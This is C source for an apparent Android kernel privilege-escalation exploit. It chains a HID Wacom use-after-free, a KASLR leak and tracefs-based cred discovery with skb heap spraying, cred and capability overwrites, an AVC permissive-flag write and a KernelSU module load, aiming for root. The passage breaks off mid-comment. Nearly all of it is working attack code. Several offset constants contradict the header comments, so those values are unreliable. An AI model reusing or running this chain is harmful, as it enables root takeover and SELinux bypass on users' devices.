/*
 * CVE-2026-99491 - HID wacom: dangling sibling touch_input UAF -> controlled call
 * Target : aarch64 Android, kernel 5.15 (uhid write ABI, shell domain)
 * Kernel : drivers/hid/wacom_sys.c as of 5.15.178 (pre-6.12.117 fix
 *          ef32877368a7 / 1178927ffa54)
 * SELinux: Enforcing (uhid write + evdev read + tracefs allowed for shell)
 * Patches: absent (shared->touch_input never cleared on sibling removal)
 * Mitig. : CFI_CLANG=y (classic CFI), KASLR on (slide leaked here), SMEP/SMAP on
 * Status : EXP - temporary KernelSU root (su -c id -> uid 0, u:r:ksu:s0)
 *
 * Chain
 * -----
 * 1. KASLR: a uhid device's descriptor carries a forged ToolSerial usage
 *    array (wacom_wac_pen_serial_enforce OOB read, CVE-2026-98499), so an
 *    INPUT2 report reads 32 bits at uhid + 88 + 4*index and delivers them
 *    as EV_MSC/MSC_SERIAL on the evdev node.  Index 2288/2289 give
 *    worker.func (uhid_device_add_worker.cfi_jt) -> slide.
 * 2. Cred discovery: the shell is in readtracefs and may write the
 *    kmem/rss_stat trigger, which enables kmem_cache_alloc/kmalloc.  A
 *    child is forked with an exec handshake; its post-exec committed cred
 *    (bytes_req 0xb0, prepare_creds call-site low21 0x18a128) and the
 *    lsm_cred_alloc blob appear as pairs in the per-CPU raw ring.
 * 3. Write primitive: the 99491 UAF frees the sibling touch input_dev
 *    (kmalloc-2k); the pad's MUTE_DEVICE report still calls input_event()
 *    on it.  Reclaiming the slot with an skb payload yields a fake
 *    input_dev whose vals pointer is arbitrary; input_handle_event()
 *    stores a fixed 8-byte input_value there with no indirect call (so
 *    classic CFI never runs):
 *      - switch word 05 00 0e 00 00 00 00 00  {EV_SW, SW_MUTE_DEVICE, 0}
 *      - SYN word: leave sw[] clear so the switch event is dropped and
 *        input_sync's EV_SYN/SYN_REPORT appends input_value(0,0,0) --
 *        eight clean zero bytes.
 * 4. Credential patch: the euid oracle writes cred+0x10 (euid=0,
 *    sgid=0x000e0005) and the child reports geteuid() through the status
 *    pipe; the live cred is the first hit.  Three overlapping stores at
 *    R+0x36/+0x3a/+0x3e pin CapEff/CapBnd = 0x0005000e0005000e
 *    (DAC_OVERRIDE, DAC_READ_SEARCH, FOWNER, SYS_MODULE, SYS_CHROOT,
 *    MAC_ADMIN, SYSLOG, WAKE_ALARM, bits 48/50) and are verified from
 *    the child's /proc/self/status.
 * 5. Permissive window without touching selinux_state: the SYN zero
 *    word sets fsuid=fsgid=0, so the child opens the root-owned 0644
 *    selinuxfs enforce file through the owner DAC bits (no
 *    CAP_DAC_OVERRIDE, whose capability-class check denies shell).  Its
 *    denied write allocates a 72-byte struct avc_node; the tracefs kmem
 *    trace identifies it (kmem_cache_alloc return low21 0xaca00).  The
 *    switch word at node+28 sets AVD_FLAGS_PERMISSIVE (avd.flags bit 0),
 *    so avc_denied() returns 0 for the cached decision and the child's
 *    own setenforce write is allowed.  selinux_state and the adjacent
 *    sel_netport_hash are never written (the old selinux_state-6 store
 *    corrupted that list and could panic a later port-255 bind).
 * 6. KernelSU bootstrap: the parent patches android13-5.15_kernelsu.ko
 *    for this boot's slide into /data/local/tmp/ksu-patched.ko (the
 *    child's fsuid 0 cannot create files there); the child loads it in
 *    the permissive window with finit_module, restores Enforcing
 *    immediately, runs ksud install and GRANT_ROOT.  su -c id then
 *    returns uid 0 in u:r:ksu:s0.
 *
 * Every target is reached through the direct vals pointer, so the old
 * anchor search and the 24-byte evdev record chain are not needed.
 *
 * Offsets are for the 5.15.178 device build (vmlinux .symtab +
 * disassembly):
 * uhid_device: input_buf@80 (size@84, data@86), waitq@4464,
 *   qlock@4488, head@4492, tail@4493, outq@4496, worker@9216.
 * input_dev: evbit@40, swbit@200, sw@464, num_vals@1520, max_vals@1524,
 *   vals@1528.
 * cred: usage@0, uid@4, gid@8, suid@0xc, sgid@0x10, euid@0x14, egid@0x18,
 *   fsuid@0x1c, fsgid@0x20, securebits@0x24, cap_inheritable@0x28,
 *   cap_permitted@0x30, cap_effective@0x38, cap_bset@0x40,
 *   cap_ambient@0x48, security@0x78.
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/input.h>
#include <linux/uhid.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "ksu_boot.h"

#define WACOM_VID 0x056a
#define PHYS_COMMON "uhidpair/99"
#define NAME_TOUCH "wacom-pair-touch"
#define NAME_PAD   "wacom-pair-pad"
#define NAME_ANCHOR "wacom-anchor"

/* Device build symbols (link-time VAs, vmlinux.elf .symtab).  INIT_WORK()
 * stores the CFI jump-table thunk, so the leaked worker.func is the
 * uhid_device_add_worker.cfi_jt address, not the function itself. */
#define SYM_UHID_WORKER     0xffffffc00983eaf8ULL /* add_worker.cfi_jt */
#define SYM_EVDEV_EVENTS    0xffffffc008f69b2cULL /* evdev_events */
#define SYM_EVDEV_EVENTS_JT 0xffffffc009816178ULL /* evdev_events.cfi_jt */
#define SYM_SELINUX_BLOB_SIZES 0xffffffc00a2fac40ULL /* selinux_blob_sizes */
#define SYM_SELINUX_STATE   0xffffffc00aa53b90ULL /* enforcing@0, checkreqprot@1,
                                                   * initialized@2, policycap@3 */
#define UHID_WAITQ_SELF     0x1178ULL             /* &waitq.head (offsetof+8) */

/* input core / evdev field offsets (5.15 build). */
#define DEV_EVBIT        40
#define DEV_SWBIT        200
#define DEV_SW           464
#define DEV_ABSBIT       152
#define DEV_ABSINFO      344
#define DEV_EVENT        496
#define DEV_GRAB         504
#define DEV_EVENT_LOCK   512
#define DEV_H_LIST       1472
#define DEV_NUM_VALS     1504
#define DEV_MAX_VALS     1508
#define DEV_VALS         1512
#define DEV_TIMESTAMP0   1544  /* timestamp[INPUT_CLK_REAL] */
#define DEV_TIMESTAMP    1552  /* timestamp[INPUT_CLK_MONO] */
#define DEV_INHIBITED    1568
#define HD_PRIVATE       0
#define HD_DEV           24
#define HD_HANDLER       32
#define HR_EVENT         8
#define HR_EVENTS        16
#define HR_FILTER        24
#define EVD_GRAB         0x58
#define CLI_HEAD         0
#define CLI_TAIL         4
#define CLI_PACKET_HEAD  8
#define CLI_BUFFER_LOCK  12
#define CLI_CLK_TYPE     72
#define CLI_REVOKED      76
#define CLI_BUFSIZE      336
#define CLI_BUFFER       344

/* stage 2: fake objects inside the anchor input_buf (A + 86 + off).
 * C_OFF_EVD must be 2 mod 8: evdev + 0x58 is loaded with ldar and has to
 * be naturally aligned. */
#define C_OFF_EVD 130   /* struct evdev (only .grab is read) */
#define C_OFF_H   512   /* struct input_handle */
#define C_OFF_P   584   /* struct input_handler */
#define C_OFF_CLI 800   /* struct evdev_client (residue-adjusted) */
#define C_OFF_E   2100  /* pre-filled input_value entry */
#define C_OFF_TS  2400  /* fake input_dev for input_get_timestamp */

/* stage 2: cred leak through the kmem tracepoint. */
#define TR_PATH "/sys/kernel/tracing"
#define TR_PAGE 4096UL
#define CRED_REQ 0xa8ULL        /* sizeof(struct cred) */
#define CRED_SITE_LOW21 0x18585cUL /* prepare_creds -> cred_jar alloc */
#define BLOB_SITE_LOW21 0xbc868UL  /* security_prepare_creds -> __kmalloc(blob) */
#define BLOB_REQ_MIN 24ULL
#define BLOB_REQ_MAX 32ULL
/* Per-policy/profile constants, measured once during research:
 * u:r:init:s0 = 72 and selinux_blob_sizes.lbs_cred = 0 on this build. */
#define SID_INIT_PROFILE 72u
#define LBS_CRED_PROFILE 0u
#define TRACE_BUF_BYTES (16UL << 20)

/* Fake-structure offsets inside input_buf data (uhid + 86).  OFF_EVDEV
 * must be 2 mod 8 so that evdev + 0x58 is naturally aligned (ldar). */
#define OFF_HANDLE 512
#define OFF_AHANDLER 592   /* input_handler for the evdev chain */
#define OFF_EVDEV  642
#define OFF_CLIENT 762
#define OFF_VALS   1200
#define OFF_FDEV   2048
/* The record that lands on A->waitq.head.next is the EV_SW event written
 * by the kernel: struct input_event { sec, usec, type=EV_SW, code=SW_MUTE_DEVICE,
 * value }.  Its low 32 bits are (code << 16) | type = 0x000e0005. */
#define EXPECT_VALUE ((14u << 16) | 5u)

#define SPRAY_LEN 1664UL
#define SPRAY_PAIRS 24

static long now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000LL + ts.tv_nsec / 1000000;
}

static int uhid_open(void) {
    int fd = open("/dev/uhid", O_RDWR | O_CLOEXEC | O_NONBLOCK);
    if (fd < 0) perror("open /dev/uhid");
    return fd;
}

static int uhid_create(int fd, const char *name, const char *phys,
                       unsigned pid, const unsigned char *rdesc, size_t rlen) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_CREATE2;
    strncpy((char *)ev.u.create2.name, name, sizeof(ev.u.create2.name) - 1);
    if (phys)
        strncpy((char *)ev.u.create2.phys, phys, sizeof(ev.u.create2.phys) - 1);
    strncpy((char *)ev.u.create2.uniq, name, sizeof(ev.u.create2.uniq) - 1);
    memcpy(ev.u.create2.rd_data, rdesc, rlen);
    ev.u.create2.rd_size = rlen;
    ev.u.create2.bus = BUS_USB;
    ev.u.create2.vendor = WACOM_VID;
    ev.u.create2.product = pid;
    if (write(fd, &ev, sizeof(ev)) < 0) {
        perror("UHID_CREATE2");
        return -1;
    }
    return 0;
}

static int uhid_destroy(int fd) {
    struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_DESTROY;
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

/* Full-event INPUT2 write for the anchor: report id 1, InRange at data[1],
 * and the 4096-byte payload (fake structures live at fixed data offsets). */
static int uhid_input2(int fd, const unsigned char *payload, int inrange) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = 6;
    if (payload)
        memcpy(ev.u.input2.data, payload, sizeof(ev.u.input2.data));
    ev.u.input2.data[0] = 0x01;           /* report id 1 */
    ev.u.input2.data[1] = inrange ? 1 : 0;/* InRange */
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

/* Raw INPUT2 write with an explicit report payload (pad trigger). */
static int uhid_input_raw(int fd, const unsigned char *data, size_t n) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = n;
    memcpy(ev.u.input2.data, data, n);
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int pump_until_start(int fd, long deadline_ms) {
    struct uhid_event ev, rep;
    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            usleep(5000);
            continue;
        }
        if (n <= 0)
            continue;
        if (ev.type == UHID_START)
            return 1;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return 0;
}

/* Wait until the uhid queue drains (two consecutive EAGAIN reads). */
static int pump_drain(int fd, long deadline_ms) {
    struct uhid_event ev, rep;
    int idle = 0;
    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            if (++idle >= 2)
                return 0;
            usleep(10000);
            continue;
        }
        idle = 0;
        if (n <= 0)
            continue;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return -1;
}

/* Descriptor: Digitizer/Pen with ToolSerial usage at array index `index`.
 * The 32-bit field reads uhid_device + 88 + 4*index in
 * wacom_wac_pen_serial_enforce(). */
static size_t gen_rdesc(unsigned index, unsigned char *out) {
    static const unsigned char tpl[] = {
        0x05, 0x0d, 0x09, 0x02, 0xa1, 0x01,
        0x05, 0x0d, 0x09, 0x20, 0xa1, 0x00,
        0x85, 0x01,
        0x05, 0x0d, 0x09, 0x32, 0x15, 0x00, 0x25, 0x01,
        0x75, 0x08, 0x95, 0x01, 0x81, 0x02,
        0x05, 0x0d, 0x1a, 0x00, 0x01,
        0x2a, 0x00, 0x00,           /* Usage Maximum (patched) */
        0x09, 0x5b,
        0x15, 0x00, 0x27, 0xff, 0xff, 0xff, 0x7f,
        0x75, 0x20, 0x95, 0x01, 0x81, 0x02,
        0xc0, 0xc0
    };
    unsigned usage_max = 0x0100 + index - 1;
    memcpy(out, tpl, sizeof(tpl));
    for (size_t i = 0; i + 2 < sizeof(tpl); i++) {
        if (out[i] == 0x2a && out[i + 3] == 0x09 && out[i + 4] == 0x5b) {
            out[i + 1] = usage_max & 0xff;
            out[i + 2] = usage_max >> 8;
            break;
        }
    }
    return sizeof(tpl);
}

/* --- evdev node discovery ------------------------------------------- */

/* Dynamic uhid devices can push the evdev minor high (event256+ was seen)
 * and a run may leave nodes behind, so keep room for the whole set. */
#define MAXEV 256
static int list_events(char names[MAXEV][16]) {
    DIR *d = opendir("/dev/input");
    int n = 0;
    struct dirent *e;
    if (!d)
        return 0;
    while ((e = readdir(d)) && n < MAXEV) {
        if (strncmp(e->d_name, "event", 5) == 0)
            snprintf(names[n++], 16, "%s", e->d_name);
    }
    closedir(d);
    return n;
}

static int find_new_event(char old[MAXEV][16], int nold, char *out, size_t outsz,
                          long timeout_ms) {
    long dl = now_ms() + timeout_ms;
    while (now_ms() < dl) {
        char cur[MAXEV][16];
        int n = list_events(cur);
        for (int i = 0; i < n; i++) {
            int seen = 0;
            for (int j = 0; j < nold; j++)
                if (!strcmp(cur[i], old[j])) { seen = 1; break; }
            if (!seen) {
                snprintf(out, outsz, "/dev/input/%s", cur[i]);
                return 0;
            }
        }
        usleep(10000);
    }
    return -1;
}

/* Read one MSC_SERIAL value from an open evdev fd (non-blocking). */
static int read_msc_serial(int evfd, unsigned *val, long timeout_ms) {
    long dl = now_ms() + timeout_ms;
    struct input_event ev;
    while (now_ms() < dl) {
        ssize_t n = read(evfd, &ev, sizeof(ev));
        if (n == (ssize_t)sizeof(ev)) {
            if (ev.type == EV_MSC && ev.code == MSC_SERIAL) {
                *val = (unsigned)ev.value;
                return 0;
            }
            continue;
        }
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK))
            usleep(5000);
        else
            usleep(5000);
    }
    return -1;
}

/* Drop queued evdev events, then send a report and read the leaked word. */
static int leak_read(int uhidfd, int evfd, const unsigned char *payload,
                     int inrange, unsigned *val) {
    struct input_event ev;
    while (read(evfd, &ev, sizeof(ev)) == (ssize_t)sizeof(ev))
        ;
    if (uhid_input2(uhidfd, payload, inrange) < 0)
        return -1;
    return read_msc_serial(evfd, val, 500);
}

/* --- UAF trigger devices (T/P pair, same as the PoC) ----------------- */

static const unsigned char rdesc_touch[] = {
    0x05, 0x0d, 0x09, 0x04, 0xa1, 0x01, 0x85, 0x01,
    0x05, 0x0d, 0x09, 0x22, 0xa1, 0x00,
    0x09, 0x42, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x05, 0x01, 0x09, 0x30,
    0x16, 0x01, 0x00, 0x26, 0xff, 0x7f,
    0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x31, 0x26, 0xff, 0x7f, 0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0xc0,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x81, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0
};

static const unsigned char rdesc_pad[] = {
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x01, 0x85, 0x02,
    0x05, 0x0d, 0x09, 0x20, 0xa1, 0x02,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x86, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x06, 0x0d, 0xff, 0x0a, 0x54, 0x04,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0, 0xc0
};

static int spray_fd[SPRAY_PAIRS][2];

static int spray_setup(void) {
    int rcv = 1048576;
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        spray_fd[p][0] = spray_fd[p][1] = -1;
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, spray_fd[p]) < 0) {
            perror("socketpair");
            return -1;
        }
        for (int e = 0; e < 2; e++) {
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_SNDBUF, &rcv, sizeof(rcv));
        }
    }
    return 0;
}

static int spray_fire(long n, const unsigned char *buf) {
    cpu_set_t saved, one;
    if (sched_getaffinity(0, sizeof(saved), &saved) < 0)
        return -1;
    long per_cpu = n / 8;
    for (int c = 0; c < 8; c++) {
        if (!CPU_ISSET(c, &saved))
            continue;
        CPU_ZERO(&one);
        CPU_SET(c, &one);
        sched_setaffinity(0, sizeof(one), &one);
        for (long i = 0; i < per_cpu; i++) {
            int p = (int)(i % SPRAY_PAIRS);
            if (write(spray_fd[p][0], buf, SPRAY_LEN) != (ssize_t)SPRAY_LEN) {
                perror("spray write");
                sched_setaffinity(0, sizeof(saved), &saved);
                return -1;
            }
        }
    }
    sched_setaffinity(0, sizeof(saved), &saved);
    return 0;
}

static int spray_spread(long n, long ms, const unsigned char *buf) {
    const long chunk = 384;
    long chunks = (n + chunk - 1) / chunk;
    long gap_us = chunks > 1 ? ms * 1000 / (chunks - 1) : 0;
    if (gap_us < 1000)
        gap_us = 1000;
    for (long c = 0; c < chunks; c++) {
        long k = (c == chunks - 1) ? n - chunk * (chunks - 1) : chunk;
        if (k > 0 && spray_fire(k, buf) < 0)
            return -1;
        if (c < chunks - 1)
            usleep(gap_us);
    }
    return 0;
}

static void spray_release(void) {
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        if (spray_fd[p][0] >= 0) {
            close(spray_fd[p][0]);
            close(spray_fd[p][1]);
            spray_fd[p][0] = spray_fd[p][1] = -1;
        }
    }
}

/* Free every sprayed skb so the next attempt can reclaim the same slot. */
static void spray_drain(void) {
    static unsigned char tmp[65536];
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        if (spray_fd[p][1] < 0)
            continue;
        for (;;) {
            ssize_t n = recv(spray_fd[p][1], tmp, sizeof(tmp), MSG_DONTWAIT);
            if (n <= 0)
                break;
        }
    }
}

/* --- anchor setup/leak helpers --------------------------------------- */

struct anchor {
    int fd;
    int evfd;
    unsigned char rdesc[64];
    size_t rlen;
    char node[32];
};

/* Create an anchor device, wait for its evdev node, probe and drain. */
static int anchor_create(struct anchor *a, unsigned index) {
    char old[MAXEV][16];
    int nold = list_events(old);
    a->rlen = gen_rdesc(index, a->rdesc);
    a->fd = uhid_open();
    if (a->fd < 0)
        return -1;
    if (uhid_create(a->fd, NAME_ANCHOR, NULL, 0x2200 + index, a->rdesc,
                    a->rlen) < 0)
        return -1;
    /* hid-wacom probe + input registration runs asynchronously and can
     * take longer than a second under load. */
    if (find_new_event(old, nold, a->node, sizeof(a->node), 3000) < 0) {
        fprintf(stderr, "[-] no evdev node for anchor index %u\n", index);
        return -1;
    }
    a->evfd = open(a->node, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (a->evfd < 0) {
        perror("open evdev");
        return -1;
    }
    if (!pump_until_start(a->fd, now_ms() + 3000)) {
        fprintf(stderr, "[-] probe did not start (index %u)\n", index);
        return -1;
    }
    pump_drain(a->fd, now_ms() + 500);
    return 0;
}

static void anchor_close(struct anchor *a) {
    if (a->evfd >= 0)
        close(a->evfd);
    if (a->fd >= 0) {
        uhid_destroy(a->fd);
        close(a->fd);
    }
    a->fd = a->evfd = -1;
}

/* Leak one 32-bit word at index `index` from a fresh anchor. */
static int leak_word(unsigned index, unsigned *val) {
    struct anchor a = { .fd = -1, .evfd = -1 };
    if (anchor_create(&a, index) < 0) {
        anchor_close(&a);
        return -1;
    }
    int rc = leak_read(a.fd, a.evfd, NULL, 1, val);
    anchor_close(&a);
    return rc;
}

/* --- stage 2: cred leak through the kmem tracepoint ------------------ */

static int trace_wr(const char *path, const char *s) {
    int fd = open(path, O_WRONLY);
    if (fd < 0)
        return -1;
    ssize_t n = write(fd, s, strlen(s));
    close(fd);
    return n < 0 ? -1 : 0;
}

static void trace_drain_cpu(int cpu) {
    static unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    /* Bounded: a live ring can otherwise be drained forever. */
    size_t total = 0;
    while (total < (16UL << 20)) {
        ssize_t n = read(fd, tmp, sizeof(tmp));
        if (n <= 0)
            break;
        total += (size_t)n;
    }
    close(fd);
}

static void trace_reset(void) {
    int fd = open(TR_PATH "/trace", O_WRONLY | O_TRUNC);
    if (fd >= 0)
        close(fd);
    for (int c = 0; c < 8; c++)
        trace_drain_cpu(c);
}

/* Fire rss_stat so the world-writable trigger enables kmem_cache_alloc. */
static void trace_kick(void) {
    size_t n = 4UL << 20;
    unsigned char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += TR_PAGE)
        p[i] = 1;
    munmap(p, n);
}

static int trace_prepare(void) {
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "!enable_event:kmem:kmem_cache_alloc\n");
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "!enable_event:kmem:kmalloc\n");
    if (trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
                 "enable_event:kmem:kmem_cache_alloc\n") != 0)
        return -1;
    /* kmem:kmalloc carries the lsm_cred_alloc kzalloc (the SELinux blob)
     * and is optional: without it the cred is still found. */
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "enable_event:kmem:kmalloc\n");
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    trace_kick();
    usleep(30000);
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    return 0;
}

static unsigned trace_u32(const unsigned char *b, size_t o) {
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}
static unsigned long long trace_u64(const unsigned char *b, size_t o) {
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

/*
 * Scan the raw per-CPU ring for kmem_cache_alloc records whose common_pid
 * matches and whose bytes_req/call_site identify prepare_creds' cred_jar
 * allocation.  The last such record is the cred the exec committed.
 */
static int g_tr_pidhit, g_tr_reqhit, g_tr_sitehit;
static unsigned long long g_tr_ptrs[8];
static int g_tr_npts;
/* cred -> lsm_cred_alloc blob pairs, in allocation order.  The blob is a
 * kzalloc(24|32) right after the cred_jar alloc in prepare_creds(). */
static unsigned long long g_pair_cred[8], g_pair_blob[8];
static int g_npairs;
static unsigned long long trace_cred_ptr(const unsigned char *b, size_t n,
                                         int pid) {
    unsigned long long last = 0, pending = 0;
    g_tr_pidhit = g_tr_reqhit = g_tr_sitehit = 0;
    g_tr_npts = 0;
    g_npairs = 0;
    for (size_t base = 0; base + TR_PAGE <= n; base += TR_PAGE) {
        unsigned long long commit = trace_u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;
        if (end > base + TR_PAGE)
            end = base + TR_PAGE;
        while (o + 4 <= end) {
            unsigned hdr = trace_u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total;
            int data = 0;
            if (tl == 29) {
                if (!td)
                    break;
                total = 4 + trace_u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + trace_u32(b, o + 4);
                data = 1;
            } else {
                total = 4 + tl * 4;
                data = 1;
            }
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 41 <= end &&
                (int)trace_u32(b, p + 4) == pid) {
                unsigned long long site = trace_u64(b, p + 8);
                unsigned long long ptr = trace_u64(b, p + 16);
                unsigned long long req = trace_u64(b, p + 24);
                g_tr_pidhit++;
                if (req == CRED_REQ) {
                    g_tr_reqhit++;
                    if (getenv("CHAIN_DEBUG") && g_tr_reqhit <= 12)
                        fprintf(stderr, "[t] req=0xb0 site=%#llx ptr=%#llx\n",
                                site, ptr);
                }
                if ((site & 0x1fffff) == CRED_SITE_LOW21)
                    g_tr_sitehit++;
                if (req == CRED_REQ &&
                    (site & 0x1fffff) == CRED_SITE_LOW21) {
                    last = ptr;
                    pending = ptr;
                    int dup = 0;
                    for (int k = 0; k < g_tr_npts; k++)
                        if (g_tr_ptrs[k] == ptr)
                            dup = 1;
                    if (!dup && g_tr_npts < 8)
                        g_tr_ptrs[g_tr_npts++] = ptr;
                } else if (pending &&
                           req >= BLOB_REQ_MIN && req <= BLOB_REQ_MAX &&
                           (site & 0x1fffff) == BLOB_SITE_LOW21) {
                    if (g_npairs < 8) {
                        g_pair_cred[g_npairs] = pending;
                        g_pair_blob[g_npairs] = ptr;
                        g_npairs++;
                    }
                    pending = 0;
                }
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return last;
}

/* avc_alloc_node's kmem_cache_alloc returns at ...88aca00, so the
 * call-site low21 is 0xaca00.  A hit gives the freshly allocated
 * avc_node whose avd.allowed can then be patched. */
#define AVC_SITE_LOW21 0xc44e0UL

#define AVC_MAX_CAND 8

static int trace_avc_ptrs(const unsigned char *b, size_t n, int pid,
                          unsigned long long *out, int max) {
    int nseen = 0;

    if (max <= 0)
        return 0;
    for (size_t base = 0; base + TR_PAGE <= n; base += TR_PAGE) {
        unsigned long long commit = trace_u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;
        if (end > base + TR_PAGE)
            end = base + TR_PAGE;
        while (o + 4 <= end) {
            unsigned hdr = trace_u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total;
            int data = 0;
            if (tl == 29) {
                if (!td)
                    break;
                total = 4 + trace_u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + trace_u32(b, o + 4);
                data = 1;
            } else {
                total = 4 + tl * 4;
                data = 1;
            }
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 41 <= end) {
                if ((int)trace_u32(b, p + 4) == pid) {
                    unsigned long long site = trace_u64(b, p + 8);
                    unsigned long long ptr = trace_u64(b, p + 16);

                    if ((site & 0x1fffff) == AVC_SITE_LOW21 && ptr) {
                        int dup = 0;

                        for (int k = 0; k < nseen; k++)
                            if (out[k] == ptr) {
                                dup = 1;
                                break;
                            }
                        if (!dup) {
                            if (nseen == max) {
                                memmove(out, out + 1,
                                        (size_t)(max - 1) * sizeof(out[0]));
                                nseen--;
                            }
                            out[nseen++] = ptr;
                        }
                    }
                }
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return nseen;
}

static long trace_read_cpu(int cpu, unsigned char *buf, size_t cap) {
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap) {
        ssize_t n = read(fd, buf + tot, cap - tot);
        if (n <= 0)
            break;
        tot += (size_t)n;
    }
    close(fd);
    return (long)tot;
}

/* The 4th field of the Uid: line in /proc/self/status is the fsuid. */
static unsigned child_fsuid(void) {
    char sb[2048];
    int f = open("/proc/self/status", O_RDONLY);
    unsigned a = 0, b = 0, c = 0, d = 0;

    if (f < 0)
        return 0xffffffffu;
    {
        int n = (int)read(f, sb, sizeof(sb) - 1);

        close(f);
        if (n <= 0)
            return 0xffffffffu;
        sb[n] = 0;
    }
    {
        char *p = strstr(sb, "\nUid:");

        if (!p)
            return 0xffffffffu;
        if (sscanf(p + 1, "Uid:\t%u\t%u\t%u\t%u", &a, &b, &c, &d) < 4)
            return 0xffffffffu;
    }
    return d;
}

static int selinux_enforce_now(void) {
    char b[8];
    int f = open("/sys/fs/selinux/enforce", O_RDONLY);
    int n;

    if (f < 0)
        return -1;
    n = (int)read(f, b, sizeof(b) - 1);
    close(f);
    if (n <= 0)
        return -1;
    b[n] = 0;
    return atoi(b);
}

/*
 * The reclaimed 2k input_dev carries its own vals pointer in the spray
 * payload, so the pad MUTE report's input_handle_event() performs
 *   dev->vals[dev->num_vals++] = {EV_SW, SW_MUTE_DEVICE, 0}
 * with a fully controlled vals pointer: a fixed 8-byte write at an
